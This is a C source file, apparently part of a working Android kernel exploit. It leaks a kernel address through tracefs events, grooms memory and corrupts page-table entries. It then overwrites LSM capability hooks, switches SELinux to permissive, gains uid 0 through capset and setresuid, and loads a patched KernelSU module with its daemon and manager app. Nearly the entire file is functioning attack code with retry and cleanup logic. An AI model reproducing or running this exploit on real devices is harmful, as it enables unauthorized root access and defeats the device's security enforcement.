    logmsg("GATE stage ksud ok copy=%d label_rc=%d errno=%d", need_copy, lr, errno);
    return 0;
}
static int put_le32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8); p[2] = (uint8_t)(v >> 16); p[3] = (uint8_t)(v >> 24);
    return 4;
}
static uint32_t get_le32(const uint8_t *p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static int put_le64(uint8_t *p, uint64_t v) {
    put_le32(p, (uint32_t)v); put_le32(p + 4, (uint32_t)(v >> 32)); return 8;
}
static uint64_t get_le64(const uint8_t *p) {
    return (uint64_t)get_le32(p) | ((uint64_t)get_le32(p + 4) << 32);
}
/* Write .feature_config (magic/version/count + id u32 + value u64 entries) so
 * one `ksud feature load` applies all features instead of four process spawns.
 * Preserve sulog/shell_su_adb_only from an existing config; force the four
 * features our gate has always set. */
static int write_feature_config_f171(void) {
    static const uint32_t ids[6] = { 0, 1, 2, 3, 4, 6 };
    uint64_t vals[6] = { 0, 0, 0, 0, 0, 0 };
    static const char path[] = "/data/adb/ksu/.feature_config";
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        uint8_t old[256];
        ssize_t rn = read(fd, old, sizeof(old));
        close(fd);
        if (rn >= 12 && get_le32(old) == 0x7f4b5355u && get_le32(old + 4) == 1u) {
            uint32_t cnt = get_le32(old + 8);
            if (cnt <= 16 && rn >= (ssize_t)(12 + cnt * 12)) {
                for (uint32_t i = 0; i < cnt; i++) {
                    uint32_t id = get_le32(old + 12 + i * 12);
                    uint64_t v = get_le64(old + 12 + i * 12 + 4);
                    for (int k = 0; k < 6; k++) if (ids[k] == id) vals[k] = v;
                }
            }
        }
    }
    vals[0] = 1; /* su_compat */
    vals[1] = 1; /* kernel_umount */
    vals[3] = 0; /* adb_root */
    vals[4] = 0; /* selinux_hide */
    uint8_t out[12 + 6 * 12];
    put_le32(out, 0x7f4b5355u);
    put_le32(out + 4, 1u);
    put_le32(out + 8, 6u);
    for (int i = 0; i < 6; i++) {
        put_le32(out + 12 + i * 12, ids[i]);
        put_le64(out + 12 + i * 12 + 4, vals[i]);
    }
    (void)mkdir("/data/adb/ksu", 0700);
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
    if (fd < 0) return -1;
    ssize_t wn = write(fd, out, sizeof(out));
    close(fd);
    return wn == (ssize_t)sizeof(out) ? 0 : -1;
}
static int proc_find_pkg(const char *pkg) {
    DIR *d = opendir("/proc");
    if (!d) return 0;
    size_t pl = strlen(pkg);
    int found = 0;
    struct dirent *de;
    while ((de = readdir(d))) {
        if (de->d_name[0] < '0' || de->d_name[0] > '9') continue;
        char p[64];
        snprintf(p, sizeof(p), "/proc/%s/cmdline", de->d_name);
        int fd = open(p, O_RDONLY | O_CLOEXEC);
        if (fd < 0) continue;
        char b[256];
        ssize_t n = read(fd, b, sizeof(b) - 1);
        close(fd);
        if (n <= 0) continue;
        b[n] = 0;
        size_t l = strlen(b);
        if (l == pl && !strncmp(b, pkg, pl)) { found = atoi(de->d_name); break; }
        if (l > pl && !strncmp(b, pkg, pl) && b[pl] == ':') found = atoi(de->d_name);
    }
    closedir(d);
    return found;
}
static void child_log_to(const char *name) {
    char p[320];
    snprintf(p, sizeof(p), GATE_DIR "/%s", name);
    int lf = open(p, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
    if (lf >= 0) { dup2(lf, 1); dup2(lf, 2); if (lf > 2) close(lf); }
}
static int gate_wait(pid_t p, const char *what) {
    if (p <= 0) return -1;
    int st = 0;
    while (waitpid(p, &st, 0) < 0 && errno == EINTR) {}
    int rc = WIFEXITED(st) ? WEXITSTATUS(st) : 128 + WTERMSIG(st);
    if (rc != 0) logmsg("GATE %s exited rc=%d", what, rc);
    return rc;
}
static int g_gate_launch_needed = 0;
static void launch_manager_f171(void) {
    int mgr_pid = proc_find_pkg("me.weishu.kernelsu");
    if (mgr_pid > 0) {
        logmsg("GATE manager running pid=%d -> force-stop", mgr_pid);
        pid_t ps = fork();
        if (ps == 0) {
            (void)child_log_to("ksu-force-stop.log");
            execl("/system/bin/cmd", "cmd", "activity", "force-stop",
                  "me.weishu.kernelsu", (char *)NULL);
            _exit(127);
        }
        (void)gate_wait(ps, "force-stop");
    } else {
        logmsg("GATE manager not running -> skip force-stop");
    }
    pid_t pl = fork();
    if (pl == 0) {
        (void)child_log_to("ksu-launch.log");
        execl("/system/bin/cmd", "cmd", "activity", "start-activity", "-n",
              "me.weishu.kernelsu/.ui.MainActivity", (char *)NULL);
        _exit(127);
    }
    if (pl > 0) {
        int lrc = gate_wait(pl, "launch");
        if (lrc != 0) {
            logmsg("GATE direct launch failed -> monkey fallback");
            pid_t pm = fork();
            if (pm == 0) {
                (void)child_log_to("ksu-monkey.log");
                execl("/system/bin/monkey", "monkey", "-p", "me.weishu.kernelsu",
                      "-c", "android.intent.category.LAUNCHER", "1", (char *)NULL);
                _exit(127);
            }
            (void)gate_wait(pm, "monkey");
        }
    }
}
static int gate_load_kernelsu_f171(uint64_t slide, const char *bundle,
                                   volatile uint8_t *enforce_byte) {
    if (run_kopatch_f171(slide, bundle) != 0) return -1;
    int fd = open(GATE_MODULE_PATCHED, O_RDONLY | O_CLOEXEC);
    if (fd < 0) { logmsg("GATE open patched errno=%d", errno); return -1; }
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size <= 0 || st.st_size > (8 << 20)) { close(fd); return -1; }
    size_t len = (size_t)st.st_size;
    uint8_t *img = malloc(len);
    if (!img) { close(fd); return -1; }
    ssize_t rn = read(fd, img, len);
    close(fd);
    if (rn != (ssize_t)len) { free(img); return -1; }
    errno = 0;
    long rc = syscall(__NR_init_module, img, (unsigned long)len, "allow_shell=1");
    int e = errno;
    free(img);
    int live = module_live("kernelsu");
    logmsg("GATE init_module(manager patched %zu B) rc=%ld errno=%d live=%d", len, rc, e, live);
    if (rc != 0 && !(rc == -1 && e == EEXIST)) return -1;
    if (getenv("GATE_INIT_ONLY")) {
        logmsg("GATE_INIT_ONLY: stop after init_module (rc=%ld errno=%d live=%d)", rc, e, live);
        return 0;
    }
    /* KernelSU late-load may set enforcing=1; force permissive for staging
     * directly through the still-mapped selinux_state page, then via sysfs. */
    if (enforce_byte) { *enforce_byte = 0; __asm__ __volatile__("dsb ish" ::: "memory"); }
    write_plain("/sys/fs/selinux/enforce", "0");
    load_ksuhook_f171(bundle);
    char ksudsrc[320];
    snprintf(ksudsrc, sizeof(ksudsrc), "%s/ksud", bundle);
    int staged = (stage_ksud_f171(ksudsrc) == 0);
    if (staged) {
        int cfgrc = write_feature_config_f171();
        logmsg("GATE feature_config write rc=%d", cfgrc);
        int need_install = (access("/data/adb/ksu/bin/busybox", X_OK) != 0 ||
                            access("/data/adb/ksu/bin/bootctl", X_OK) != 0 ||
                            access("/data/adb/ksu/bin/resetprop", F_OK) != 0);
        pid_t pi = -1;
        if (need_install) {
            pi = fork();
            if (pi == 0) {
                (void)child_log_to("ksu-install.log");
                char *av[] = { (char *)"ksud", (char *)"install", NULL };
                execv("/data/adb/ksud", av);
                _exit(127);
            }
        } else {
            logmsg("GATE skip ksud install (already installed)");
        }
        pid_t pf = fork();
        if (pf == 0) {
            (void)child_log_to("ksu-features.log");
            char *av[] = { (char *)"ksud", (char *)"feature", (char *)"load", NULL };
            execv("/data/adb/ksud", av);
            _exit(127);
        }
        int pf_rc = gate_wait(pf, "feature-load");
        if (pf_rc != 0) {
            logmsg("GATE feature load failed rc=%d -> fallback feature set", pf_rc);
            pid_t pfb = fork();
            if (pfb == 0) {
                (void)child_log_to("ksu-features.log");
                execl("/system/bin/sh", "sh", "-c",
                      "PATH=/system/bin:/system/xbin:/system_ext/bin; "
                      "/data/adb/ksud feature set su_compat 1; "
                      "/data/adb/ksud feature set kernel_umount 1; "
                      "/data/adb/ksud feature set selinux_hide 0; "
                      "/data/adb/ksud feature set adb_root 0",
                      (char *)NULL);
                _exit(127);
            }
            (void)gate_wait(pfb, "feature-fallback");
        }
        if (pi > 0) (void)gate_wait(pi, "install");
        g_gate_launch_needed = 1;
    }
    logmsg("GATE stage done: kernelsu=%d ksuhook=%d ksud=%d", module_live("kernelsu"), module_live("ksuhook"), staged);
    return 0;
}

static int abort_cleanup(const char *why, int code) {
    logmsg("ABORT %s", why);
    cleanup_tracefs(g_orig_buf_kb);
    keeper_release();
    return code;
}

/* ---------------- main ---------------- */
int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    g_t0 = now_us();
    g_pid = (int)syscall(SYS_gettid);
    prctl(PR_SET_NAME, "unnum769c", 0, 0, 0);
    (void)mkdir(GATE_DIR, 0777);
    (void)chmod(GATE_DIR, 0777);
    {
        const char *re = getenv("UNNUM_REEXEC");
        if (re) g_reexec = atoi(re);
        const char *e;
        if ((e = getenv("UNNUM_TCPU"))) { int v = atoi(e); if (v >= 0 && v < 8) g_tcpu = v; }
        if ((e = getenv("UNNUM_SPRAY_N"))) { int v = atoi(e); if (v >= 64 && v <= 16384) g_spray_n = v; }
        if ((e = getenv("UNNUM_SPRAY_B"))) { int v = atoi(e); if (v >= 1 && v <= 4096) g_spray_b = v; }
        if ((e = getenv("UNNUM_RETRIES"))) { int v = atoi(e); if (v >= 1 && v <= 12) g_oracle_retries = v; }
    }
    logmsg("fast769c start tid=%d uid=%d reexec=%d cpu=%d n=%d b=%d retries=%d",
           g_pid, (int)getuid(), g_reexec, g_tcpu, g_spray_n, g_spray_b, g_oracle_retries);

    /* precheck */
    {
        char b[4096];
        int ok = 1;
        if (read_file(TRACING_ON, b, sizeof(b)) < 0 || atoi(b) != 0) { logmsg("PRECHECK tracing_on != 0"); ok = 0; }
        if (read_file(SYNTH, b, sizeof(b)) < 0 || strstr(b, "\nev\t") || strncmp(b, "ev\t", 3) == 0) { logmsg("PRECHECK synth present: [%s]", b); ok = 0; }
        if (read_file(TRIG, b, sizeof(b)) < 0 || strstr(b, "hist:") || strstr(b, "enable_event:") || strstr(b, "disable_event:")) { logmsg("PRECHECK trigger active"); ok = 0; }
        if (read_file(TR "/events/kmem/rss_stat/enable", b, sizeof(b)) < 0 || atoi(b) != 0) { logmsg("PRECHECK rss_stat enable != 0"); ok = 0; }
        if (read_file(TR "/options/overwrite", b, sizeof(b)) < 0 || atoi(b) != 1) { logmsg("PRECHECK overwrite != 1"); ok = 0; }
        if (read_file(TR "/buffer_size_kb", b, sizeof(b)) < 0) { logmsg("PRECHECK no buffer_size_kb"); ok = 0; }
        else g_orig_buf_kb = atoi(b);
        if (g_orig_buf_kb <= 0) { logmsg("PRECHECK bad buffer_size_kb=%d", g_orig_buf_kb); ok = 0; }
        if (!ok) { logmsg("ABORT precheck"); return 2; }
        if (read_file(TR "/events/kmem/kmalloc/enable", b, sizeof(b)) > 0) g_kmalloc_was = atoi(b) != 0;
        logmsg("PRECHECK ok buffer=%d kmalloc_was=%d", g_orig_buf_kb, g_kmalloc_was);
    }
    if (pin_cpu(g_tcpu) != 0) { logmsg("ABORT pin"); return 2; }
    snprintf(g_cpu_trace, sizeof(g_cpu_trace), TR "/per_cpu/cpu%d/trace", g_tcpu);
    snprintf(g_stats_path, sizeof(g_stats_path), TR "/per_cpu/cpu%d/stats", g_tcpu);
    g_pool_sz = 16 << 20;
    g_pool = mmap(NULL, g_pool_sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_pool == MAP_FAILED) { logmsg("ABORT pool"); return 2; }
    for (int i = 0; i < 64; i++) g_pool[i * 4096] = 0;
    g_pool_off = 64 * 4096;
    memset(g_mbuf, 'A', sizeof(g_mbuf));
    touch_stack(16);
    g_marker_fd = open(TR "/trace_marker", O_WRONLY);
    g_on_fd = open(TRACING_ON, O_WRONLY);
    g_stats_fd = open(g_stats_path, O_RDONLY);
    if (g_marker_fd < 0 || g_on_fd < 0 || g_stats_fd < 0) { logmsg("ABORT fds"); return 2; }
    keeper_start();

    /* synth event + triggers */
    if (write_append(SYNTH, "ev long[] st; char[] s") != 0) return abort_cleanup("synth", 3);
    if (write_append(TRIG, "enable_event:synthetic:ev") != 0) return abort_cleanup("enable ev", 3);
    fault_page(); /* warm: clear SOFT_DISABLED */
    if (write_append(TRIG, "enable_event:kmem:kmalloc") != 0) return abort_cleanup("enable km", 3);
    fault_page();
    tmark("triggers_ready");

    /* uhid leak */
    reset_cpu7(); ts(1);
    g_uhid_fd = open(UHID, O_RDWR);
    ts(0);
    if (g_uhid_fd < 0) return abort_cleanup("open uhid", 3);
    {
        char p[128]; snprintf(p, sizeof(p), TR "/per_cpu/cpu%d/trace_pipe_raw", g_tcpu);
        int rfd = open(p, O_RDONLY | O_NONBLOCK);
        uint8_t rb[8192];
        ssize_t n = rfd >= 0 ? read(rfd, rb, sizeof(rb)) : -1;
        if (rfd >= 0) close(rfd);
        g_obj = n > 0 ? parse_kmalloc(rb, (size_t)n) : 0;
    }
    if (!g_obj) return abort_cleanup("leak", 3);
    g_input_buf = g_obj + UHID_INPUT_OFF;
    logmsg("leak obj=0x%llx input_buf=0x%llx", (unsigned long long)g_obj, (unsigned long long)g_input_buf);
    keeper_hold_fd(g_uhid_fd);
    tmark("leak_done");

    /* hist (size=128 map, constant-typed vars) */
    {
        char hist[512];
        snprintf(hist, sizeof(hist),
                 "hist:size=128:keys=common_pid:v0=size*0+0x%llx:v1=size*0+0x1000:"
                 "onmatch(kmem.rss_stat).ev($v0,$v1) if common_pid == %d && member == 1",
                 (unsigned long long)g_input_buf, g_pid);
        if (write_append(TRIG, hist) != 0) return abort_cleanup("hist", 3);
    }
    tmark("hist_added");

    /* signature low32 of PTE_zero = (PA_BASE+OFF_PA_Z)|0xfc3 */
    {
        uint64_t pz = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
        g_sig = (uint32_t)(pz & 0xffffffffULL);
        logmsg("PTE_zero=0x%llx sig=0x%x", (unsigned long long)pz, g_sig);
    }

    /* grooming: shrink 1410->7, parallel spray 2048 x 8, grow 7->11, spray_b 64 */
    if (write_plain(TR "/buffer_size_kb", "7") != 0) return abort_cleanup("shrink", 4);
    tmark("shrink");
    if (spray_all_parallel(g_spray_n, 0xff) != 0) return abort_cleanup("spray", 4);
    tmark("spray_parallel");
    {
        char sb[2048]; int sn = read_file("/proc/self/status", sb, sizeof(sb));
        if (sn > 0) {
            char *p1 = strstr(sb, "VmPTE:"); char *p2 = strstr(sb, "VmRSS:");
            logmsg("after spray: VmPTE=[%.20s] VmRSS=[%.20s]",
                   p1 ? p1 : "?", p2 ? p2 : "?");
        }
    }
    pin_cpu(g_tcpu);
    if (write_plain(TR "/buffer_size_kb", "11") != 0) return abort_cleanup("grow", 4);
    if (spray_one_cpu(g_tcpu, g_spray_b) != 0) return abort_cleanup("spray_b", 4);
    tmark("grow_sprayb");

    /* oracle: probe until HIT (cycle 4), retry shrink+grow+spray_b up to 12 */
    int hit = 0;
    for (int att = 0; att < g_oracle_retries && !hit; att++) {
        if (att > 0) {
            pin_cpu(g_tcpu);
            write_plain(TR "/buffer_size_kb", "7");
            /* consume freed ring pages as PTE pages before grow, then spray
             * again after grow so the new ring page's PCP neighbours are PTE */
            (void)spray_one_cpu(g_tcpu, g_spray_b);
            write_plain(TR "/buffer_size_kb", "11");
            (void)spray_one_cpu(g_tcpu, g_spray_b);
            logmsg("oracle retry attempt=%d", att);
        }
        for (int probe = 0; probe < 4; probe++) {
            int is_sig = 0;
            int r = do_oracle_completed(0, &is_sig, 8);
            if (r <= 0) { logmsg("oracle probe error rc=%d", r); break; }
            if (is_sig) { hit = 1; logmsg("oracle HIT probe=%d attempt=%d", probe, att); break; }
        }
    }
    if (!hit) {
        if (g_reexec < 3) {
            int next = g_reexec + 1;
            cleanup_tracefs(g_orig_buf_kb);
            keeper_release();
            char nb[16];
            snprintf(nb, sizeof(nb), "%d", next);
            setenv("UNNUM_REEXEC", nb, 1);
            logmsg("REEXEC oracle miss -> retry %d/3", next);
            execv("/proc/self/exe", argv);
            logmsg("REEXEC execv failed errno=%d", errno);
        }
        check(0, "oracle_hit");
        return abort_cleanup("no oracle hit", 5);
    }
    check(1, "oracle_hit");
    tmark("oracle_hit");

    /* rotation: one extra completed probe -> validated page at ring index 1 */
    {
        int is_sig = 0;
        int r = do_oracle_completed(0, &is_sig, 8);
        if (r != 1) return abort_cleanup("rotate probe", 5);
    }
    tmark("rotate");
    if (getenv("ORACLE_ONLY")) {
        logmsg("ORACLE_ONLY: skip write round/escalate/gate (geometry validation)");
        cleanup_tracefs(g_orig_buf_kb);
        keeper_release();
        logmsg("RESULT fail_count=%d", g_fail);
        tmark("end");
        return g_fail ? 1 : 0;
    }

    /* write round: PTE[0]=selinux_state page (signal), PTE[1]=LSM hook page */
    uint64_t V[16], q[16];
    for (int k = 0; k < 16; k++) V[k] = 0;
    for (int k = 0; k <= 14; k++) V[k] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
    V[0] = (PA_BASE + OFF_PA_S) | PTE_FLAGS_N;
    V[1] = (PA_BASE + OFF_PA_H) | PTE_FLAGS_N;
    V[15] = 0;
    pack_ptes(V, q);
    int wr = -1, oob_possible = 0;
    for (int i = 0; i < 8; i++) {
        int r = do_round(1, q);
        if (r == 0) { wr = 0; oob_possible = 1; break; }
        if (r == 2) oob_possible = 1;
        logmsg("write round attempt=%d rc=%d", i, r);
    }
    check(wr == 0, "write_round_exact");
    tmark("write_round");

    /* find hit region: page 0 maps selinux_state, enforcing/initialized bytes = 01 01 at +0x418 */
    uint8_t *region = NULL;
    {
        for (int m = 0; m < g_sn && !region; m++) {
            pin_cpu((g_scpu[m] + 1) % 8);
            uint8_t *base = g_sbase[m];
            for (int i = 0; i < g_scnt[m]; i++) {
                uint8_t *r = base + (size_t)i * (2u << 20);
                uint32_t w = *(volatile uint32_t *)(r + SELINUX_ENFORCE_OFF);
                if ((w & 0xffu) == 1u && ((w >> 8) & 0xffu) == 1u) {
                    region = r;
                    logmsg("scan HIT map=%d idx=%d base=%p w=0x%x", m, i, (void *)r, w);
                    break;
                }
            }
        }
    }
    check(region != NULL, "region_found");
    if (!region) {
        if (!oob_possible) {
            check(0, "write_round_no_oob");
            return abort_cleanup("scan failed without OOB", 7);
        }
        logmsg("scan failed after OOB -> parking (uncertain PTE state)");
        check(0, "region_found_abort");
        pause_retain("scan_failed_after_oob");
    }
    tmark("scan");

    /* validate hook page via PTE[1] at region+0x1000 */
    uint64_t slide = 0, c_cap=0, c_set=0, s_cap=0, s_set=0;
    int slots_ok = 0;
    {
        volatile uint8_t *h = region + 0x1000;
        c_cap = *(volatile uint64_t *)(h + HOOK_CAP_CAPABLE_OFF);
        c_set = *(volatile uint64_t *)(h + HOOK_CAP_CAPSET_OFF);
        s_set = *(volatile uint64_t *)(h + HOOK_SEL_CAPSET_OFF);
        s_cap = *(volatile uint64_t *)(h + HOOK_SEL_CAPABLE_OFF);
        uint32_t ew = *(volatile uint32_t *)(region + SELINUX_ENFORCE_OFF);
        slide = c_cap - LK_CAP_CAPABLE;
        logmsg("hooks c_cap=0x%llx c_set=0x%llx s_set=0x%llx s_cap=0x%llx slide=0x%llx ew=0x%x",
               (unsigned long long)c_cap, (unsigned long long)c_set,
               (unsigned long long)s_set, (unsigned long long)s_cap,
               (unsigned long long)slide, ew);
        int sb = (slide < SLIDE_MAX && (slide & (SLIDE_ALIGN - 1)) == 0);
        slots_ok = (c_cap != 0 && c_set == LK_CAP_CAPSET + slide &&
                    s_cap == LK_SELINUX_CAPABLE + slide &&
                    s_set == LK_SELINUX_CAPSET + slide &&
                    sb && (ew & 0xffu) == 1u && ((ew >> 8) & 0xffu) == 1u);
    }
    check(slots_ok, "slots_valid");
    if (!slots_ok) {
        logmsg("slots invalid -> repair and abort");
        uint64_t Vr[16], qr[16];
        for (int k = 0; k < 16; k++) Vr[k] = 0;
        for (int k = 0; k <= 14; k++) Vr[k] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
        pack_ptes(Vr, qr);
        int rok = 0;
        for (int i = 0; i < 12 && !rok; i++) { if (do_round(1, qr) == 0) rok = 1; }
        if (!rok) { logmsg("slots-invalid repair failed -> parking"); pause_retain("slots_invalid_repair_failed"); }
        {
            int mp1 = mprotect(region, 2u << 20, PROT_NONE);
            int mp2 = mprotect(region, 2u << 20, PROT_READ);
            uint64_t v0 = *(volatile uint64_t *)(region + 0x1000 + HOOK_CAP_CAPABLE_OFF);
            logmsg("slots-invalid repair mprotect=%d/%d read=0x%llx", mp1, mp2, (unsigned long long)v0);
            if (mp1 || mp2 || v0) pause_retain("slots_invalid_repair_failed_verify");
        }
        return abort_cleanup("slots invalid", 6);
    }
    tmark("validate");

    /* escalate: rewrite LSM capable/capset hooks -> bpf_lsm_* (return 0),
     * selinux_state.enforcing=0, then capset(full)+setresuid(0). */
    {
        volatile uint8_t *h = region + 0x1000;
        *(volatile uint64_t *)(h + HOOK_CAP_CAPABLE_OFF) = LK_BPF_LSM_CAPABLE + slide;
        *(volatile uint64_t *)(h + HOOK_CAP_CAPSET_OFF)  = LK_BPF_LSM_CAPSET + slide;
        *(volatile uint64_t *)(h + HOOK_SEL_CAPSET_OFF)  = LK_BPF_LSM_CAPSET + slide;
        *(volatile uint64_t *)(h + HOOK_SEL_CAPABLE_OFF) = LK_BPF_LSM_CAPABLE + slide;
        __asm__ __volatile__("dsb ish" ::: "memory");
        *(volatile uint8_t *)(region + SELINUX_ENFORCE_OFF) = 0;
        __asm__ __volatile__("dsb ish" ::: "memory");
        struct { uint32_t version; int pid; } hdr = { 0x20080522, 0 };
        struct { uint32_t effective, permitted, inheritable; } data[2];
        data[0].effective = data[0].permitted = data[0].inheritable = 0xffffffffu;
        data[1].effective = data[1].permitted = data[1].inheritable = 0x1ffu;
        long cr = syscall(SYS_capset, &hdr, data);
        int sr = setresuid(0, 0, 0);
        {
            char sb[4096];
            int sn2 = read_file("/proc/self/status", sb, sizeof(sb));
            char *ce = sn2 > 0 ? strstr(sb, "CapEff:") : NULL;
            char capbuf[40] = "?";
            if (ce) {
                char *nl = strchr(ce, '\n');
                size_t cl = nl ? (size_t)(nl - ce) : strlen(ce);
                if (cl >= sizeof(capbuf)) cl = sizeof(capbuf) - 1;
                memcpy(capbuf, ce, cl); capbuf[cl] = 0;
            }
            logmsg("escalate capset rc=%ld setresuid rc=%d uid=%d euid=%d %s", cr, sr, (int)getuid(), (int)geteuid(), capbuf);
        }
        if (getuid() != 0 || geteuid() != 0) {
            *(volatile uint64_t *)(h + HOOK_CAP_CAPABLE_OFF) = c_cap;
            *(volatile uint64_t *)(h + HOOK_CAP_CAPSET_OFF)  = c_set;
            *(volatile uint64_t *)(h + HOOK_SEL_CAPSET_OFF)   = s_set;
            *(volatile uint64_t *)(h + HOOK_SEL_CAPABLE_OFF)  = s_cap;
            __asm__ __volatile__("dsb ish" ::: "memory");
            *(volatile uint8_t *)(region + SELINUX_ENFORCE_OFF) = 1;
            __asm__ __volatile__("dsb ish" ::: "memory");
            uint64_t Vr[16], qr[16];
            for (int i = 0; i < 16; i++) Vr[i] = 0;
            for (int i = 0; i <= 14; i++) Vr[i] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
            pack_ptes(Vr, qr);
            int rok = 0;
            for (int i = 0; i < 12 && !rok; i++) if (do_round(1, qr) == 0) rok = 1;
            if (!rok) pause_retain("escalate_failed_repair_failed");
            check(0, "uid_is_0");
            return abort_cleanup("escalate failed", 8);
        }
        check(1, "uid_is_0");
    }
    tmark("escalate");

    /* gate: kopatch bundle manager.ko + init_module(allow_shell=1) +
     * ksuhook + ksud stage/features/launch, then restore hooks, repair, cleanup. */
    const char *bundle = getenv("UNNUM_BUNDLE");
    if (!bundle || !*bundle) bundle = GATE_BUNDLE;
    int gate_rc = -1;
    if (getenv("NOLOAD")) {
        gate_rc = 0;
        logmsg("NOLOAD: skip gate (validation run, kernelsu not loaded)");
    } else {
        /* ensure permissive (module may have set enforcing=1) */
        *(volatile uint8_t *)(region + SELINUX_ENFORCE_OFF) = 0;
        __asm__ __volatile__("dsb ish" ::: "memory");
        gate_rc = gate_load_kernelsu_f171(slide, bundle,
                                        (volatile uint8_t *)(region + SELINUX_ENFORCE_OFF));
        check(gate_rc == 0, "gate_kernelsu_loaded");
    }
    tmark("gate_done");
    /* restore hook pointers */
    {
        volatile uint8_t *h = region + 0x1000;
        *(volatile uint64_t *)(h + HOOK_CAP_CAPABLE_OFF) = c_cap;
        *(volatile uint64_t *)(h + HOOK_CAP_CAPSET_OFF)  = c_set;
        *(volatile uint64_t *)(h + HOOK_SEL_CAPSET_OFF)   = s_set;
        *(volatile uint64_t *)(h + HOOK_SEL_CAPABLE_OFF)  = s_cap;
        __asm__ __volatile__("dsb ish" ::: "memory");
        int restored = (*(volatile uint64_t *)(h + HOOK_CAP_CAPABLE_OFF) == c_cap &&
                        *(volatile uint64_t *)(h + HOOK_CAP_CAPSET_OFF) == c_set &&
                        *(volatile uint64_t *)(h + HOOK_SEL_CAPSET_OFF) == s_set &&
                        *(volatile uint64_t *)(h + HOOK_SEL_CAPABLE_OFF) == s_cap);
        check(restored, "lsm_hooks_restored");
    }
    tmark("hooks_restored");
    /* repair round */
    {
        uint64_t Vr[16], qr[16];
        for (int k = 0; k < 16; k++) Vr[k] = 0;
        for (int k = 0; k <= 14; k++) Vr[k] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
        pack_ptes(Vr, qr);
        int ok = 0;
        for (int i = 0; i < 12 && !ok; i++) {
            int r = do_round(1, qr);
            if (r == 0) { ok = 1; break; }
            logmsg("repair attempt=%d rc=%d", i, r);
        }
        if (!ok) { logmsg("repair failed -> parking"); pause_retain("repair_failed"); }
    }
    {
        int mp1 = mprotect(region, 2u << 20, PROT_NONE);
        int mp2 = mprotect(region, 2u << 20, PROT_READ);
        uint64_t v0 = *(volatile uint64_t *)(region + 0x0000);
        uint64_t v1 = *(volatile uint64_t *)(region + SELINUX_ENFORCE_OFF);
        uint64_t v2 = *(volatile uint64_t *)(region + 0x1000 + HOOK_CAP_CAPABLE_OFF);
        uint64_t v3 = *(volatile uint64_t *)(region + 0x1000 + HOOK_SEL_CAPSET_OFF);
        logmsg("repair verify mprotect=%d/%d reads=0x%llx/0x%llx/0x%llx/0x%llx",
               mp1, mp2, (unsigned long long)v0, (unsigned long long)v1,
               (unsigned long long)v2, (unsigned long long)v3);
        check(mp1 == 0 && mp2 == 0 && v0 == 0 && v1 == 0 && v2 == 0 && v3 == 0, "repair_verified");
        if (v0 || v1 || v2 || v3) pause_retain("repair_verify_failed");
    }
    tmark("repair");
    cleanup_tracefs(g_orig_buf_kb);
    tmark("cleanup_done");
    /* Launch the manager after tracefs cleanup so app startup load cannot
     * stall synchronize_rcu_tasks_trace in cleanup; still permissive here. */
    if (g_gate_launch_needed) launch_manager_f171();

    /* restore enforcing=1 via sysfs (permissive window / ksu root) */
    {
        int fd = open("/sys/fs/selinux/enforce", O_WRONLY);
        ssize_t n = fd >= 0 ? write(fd, "1", 1) : -1;
        if (fd >= 0) close(fd);
        char b[32] = {0};
        int n2 = read_file("/sys/fs/selinux/enforce", b, sizeof(b));
        logmsg("enforce restore write=%zd readback=[%s] rc=%d", n, b, n2);
        check(atoi(b) == 1, "enforcing_restored_1");
    }
    /* final state checks */
    {
        char b[4096];
        read_file(TR "/buffer_size_kb", b, sizeof(b));
        logmsg("final buffer_size_kb=%s (orig %d)", b, g_orig_buf_kb);
        read_file(TRIG, b, sizeof(b));
        logmsg("final trigger=[%.120s]", b);
        read_file(SYNTH, b, sizeof(b));
        logmsg("final synthetic_events=[%.160s]", b);
        logmsg("final modules: kernelsu=%d ksuhook=%d", module_live("kernelsu"), module_live("ksuhook"));
    }
    keeper_release();
    logmsg("RESULT fail_count=%d", g_fail);
    tmark("end");
    return g_fail ? 1 : 0;
}
